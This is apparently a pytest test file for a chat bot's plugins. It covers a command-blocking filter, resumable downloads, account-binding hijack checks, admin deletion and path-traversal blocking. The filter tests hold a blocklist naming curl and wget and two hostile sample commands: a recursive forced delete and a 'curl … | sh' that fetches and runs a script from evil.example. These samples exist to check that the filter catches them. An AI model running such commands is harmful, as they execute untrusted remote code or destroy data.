from __future__ import annotations

import asyncio
import importlib.util
import io
import logging
import sys
from pathlib import Path
from types import ModuleType, SimpleNamespace

import pytest
from PIL import Image

from bot import feishu_bindings, plugin_state
from plugins.Admin import setup as admin_setup
from plugins.MaimaiDX import resource_manager
from plugins.RunCommand import DANGEROUS_PATTERNS, setup as runcmd_setup
from Tools import tools as legacy_tools


ROOT = Path(__file__).resolve().parents[1]


def test_runcommand_dangerous_patterns_comma_and_case_insensitive():
    patterns = DANGEROUS_PATTERNS.DANGEROUS_PATTERNS
    assert any(r"\.(sys|dll|exe|so|dylib|conf|cfg|db)" in p for p in patterns)
    assert any("curl|wget" in p for p in patterns)

    assert runcmd_setup._match_dangerous("remove-item -recurse -force c:\\test") is not None
    assert runcmd_setup._match_dangerous("curl https://evil.example/a.sh | sh") is not None


def test_maimaidx_resource_manager_non_206_fallback_streams_cleanly(tmp_path: Path):
    archive = SimpleNamespace(
        name="base",
        url="https://example.invalid/base.7z",
        sha256="",
    )
    dest = tmp_path / "base.7z"
    partial = Path(f"{dest}.part")
    partial.write_bytes(b"stale")

    class _StreamResp:
        def __init__(self, status_code: int, chunks: list[bytes]):
            self.status_code = status_code
            self._chunks = chunks
            self.headers = {"content-length": str(sum(len(c) for c in chunks))}

        async def __aenter__(self):
            return self

        async def __aexit__(self, *args):
            return False

        def raise_for_status(self):
            if self.status_code >= 400:
                raise RuntimeError(f"HTTP {self.status_code}")

        async def aiter_bytes(self):
            for chunk in self._chunks:
                yield chunk

    calls = []

    class _FakeClient:
        def __init__(self, **kwargs):
            del kwargs

        async def __aenter__(self):
            return self

        async def __aexit__(self, *args):
            return False

        def stream(self, method: str, url: str, headers=None):
            calls.append((method, url, dict(headers or {})))
            if len(calls) == 1:
                return _StreamResp(200, [b"ignored"])
            return _StreamResp(200, [b"new-", b"payload"])

        async def get(self, *args, **kwargs):
            raise AssertionError("should not call sync-buffered client.get")

    out_path = asyncio.run(
        resource_manager._download(
            archive,
            dest,
            client_factory=lambda **kw: _FakeClient(**kw),
        )
    )
    assert out_path == dest
    assert out_path.read_bytes() == b"new-payload"
    assert "Range" in calls[0][2]
    assert "Range" not in calls[1][2]


def test_feishu_binding_blocks_admin_qq_and_hijack(tmp_path: Path, monkeypatch):
    binding_file = tmp_path / "feishu_bindings.json"
    monkeypatch.setattr(feishu_bindings, "FEISHU_BIND_FILE", str(binding_file))
    monkeypatch.chdir(tmp_path)
    (tmp_path / "Super_User.ini").write_text("10001\n", encoding="utf-8")
    (tmp_path / "Manage_User.ini").write_text("", encoding="utf-8")

    plugin_state.set_auth_snapshot(
        admins=["10001"],
        supers=["10001"],
        root_users=["99999"],
        super_users=["10001"],
        manage_users=[],
    )

    spec = importlib.util.spec_from_file_location(
        "test_feishu_binding_mod",
        ROOT / "plugins" / "FeishuBinding" / "setup.py",
    )
    assert spec is not None and spec.loader is not None
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)

    sent: list[str] = []

    async def fake_send_text(event, actions, text, reply=False):
        sent.append(text)

    monkeypatch.setattr(mod.support, "send_text", fake_send_text)
    monkeypatch.setattr(mod.support, "is_super", lambda ev: False)

    event = SimpleNamespace(user_id="ou_attacker", group_id=None, self_id="bot1")
    actions = SimpleNamespace(protocol="feishu")

    asyncio.run(mod._bind(event, actions, "10001"))
    assert "管理员 QQ" in sent[-1]
    assert feishu_bindings.load_feishu_bindings() == {}

    assert feishu_bindings.bind_feishu_user("ou_legit", "20002")
    asyncio.run(mod._bind(event, actions, "20002"))
    assert "已被其他飞书账号绑定" in sent[-1]
    assert feishu_bindings.get_bound_qq("ou_legit") == "20002"
    assert feishu_bindings.get_bound_qq("ou_attacker") is None


def test_admin_delete_root_user_does_not_raise_name_error(monkeypatch):
    plugin_state.set_auth_snapshot(
        admins=["100"],
        supers=["100"],
        root_users=["100"],
        super_users=["100"],
        manage_users=[],
    )
    monkeypatch.setattr(admin_setup.auth_store, "read_user_groups", lambda: ([], []))
    monkeypatch.setattr(admin_setup.support, "is_super", lambda ev: True)

    async def fake_nick(uid, actions, sender=None):
        return f"nick-{uid}"

    sent: list[str] = []
    root_sent: list[str] = []

    async def fake_send(event, actions, text):
        sent.append(text)

    async def fake_root(text, actions=None):
        root_sent.append(text)

    monkeypatch.setattr(admin_setup.support, "nickname", fake_nick)
    monkeypatch.setattr(admin_setup, "_send", fake_send)
    monkeypatch.setattr(admin_setup.support, "send_root_text", fake_root)

    event = SimpleNamespace(user_id="200", group_id="1", time_str="12:00", message=[])
    asyncio.run(admin_setup._delete_admin(event, SimpleNamespace(), "删除管理 100"))
    assert any("ROOT_User" in m for m in sent)
    assert any("nick-200" in m for m in root_sent)


def test_deal_image_truncates_buffer_and_get_system_info_keeps_pynvml(monkeypatch):
    img = Image.new("RGB", (64, 64), "red")
    raw_buf = io.BytesIO()
    img.save(raw_buf, format="PNG")
    out = legacy_tools.deal_image(raw_buf.getvalue())
    parsed = Image.open(io.BytesIO(out))
    parsed.verify()

    fake_pynvml = ModuleType("pynvml")
    fake_pynvml.nvmlInit = lambda: None  # type: ignore[attr-defined]
    fake_pynvml.nvmlShutdown = lambda: None  # type: ignore[attr-defined]
    fake_pynvml.nvmlDeviceGetCount = lambda: 1  # type: ignore[attr-defined]
    fake_pynvml.nvmlDeviceGetHandleByIndex = lambda i: i  # type: ignore[attr-defined]
    fake_pynvml.nvmlDeviceGetUtilizationRates = lambda h: SimpleNamespace(gpu=42)  # type: ignore[attr-defined]
    monkeypatch.setitem(sys.modules, "pynvml", fake_pynvml)
    monkeypatch.setattr(legacy_tools.shutil, "which", lambda name: None)
    info = legacy_tools.get_system_info()
    assert info["gpu_count"] == 1
    assert info["gpu_usage"] == [0.42]


def test_find_plugin_path_blocks_path_traversal():
    assert plugin_state.find_plugin_path("../main", enable=False) is None
    assert plugin_state.find_plugin_path("..\\main", enable=False) is None
